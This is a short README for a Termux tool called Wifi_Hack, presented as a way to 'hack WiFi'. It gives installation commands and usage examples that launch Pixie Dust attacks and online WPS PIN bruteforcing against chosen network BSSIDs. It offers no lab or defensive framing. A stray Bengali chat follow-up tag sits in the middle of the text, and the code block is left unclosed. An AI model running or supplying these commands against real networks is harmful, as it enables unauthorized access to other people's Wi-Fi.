## Wifi_Hack
### Hack WIfi Using Termux! (Requires Root)

<p align="center"><img src="https://i.ibb.co/K74g0SC/hulu.jpg"></p>

### Installation :

```bash
apt update && apt upgrade
pkg install -y root-repo
pkg install -y git sudo python wpa-supplicant pixiewps iw
git clone https://github.com/skhassandx/Wifi_Hack.git
cd Wifi_Hack
chmod +x birihack.py
sudo python birihack.py --help

#### Example : `sudo python birihack.py -i wlan0 -K`

<FollowUp label="Termux-এ চালানোর আগে কি `python3 -m py_compile birihack.py` কমান্ডের আউটপুট বা আরেকটি ফ্ল্যাগ (যেমন `--stop-on-success`) যোগ করবেন?" query="birihack.py ফাইলে প্রথম সফল SSID পাওয়ার পর কিউ থামানোর জন্য --stop-on-success ফ্ল্যাগ যোগ করে দিন।"/>

#### Note: 
**First turn off your Wifi.**
- Show avaliable networks and start Pixie Dust attack on a specified network.
- `sudo python birihack.py -i wlan0 -K`
- - Start Pixie Dust attack on a specified BSSID:
`sudo python birihack.py -i wlan0 -b 00:91:4C:C3:AC:28 -K`
- Launch online WPS bruteforce with the specified first half of the PIN:
- `sudo python birihack.py -i wlan0 -b 00:90:4C:C1:AC:21 -B -p 1234`
### Troubleshooting
**"Device or resource busy (-16)" - Turn on Wifi and Then Turn off Wifi.**
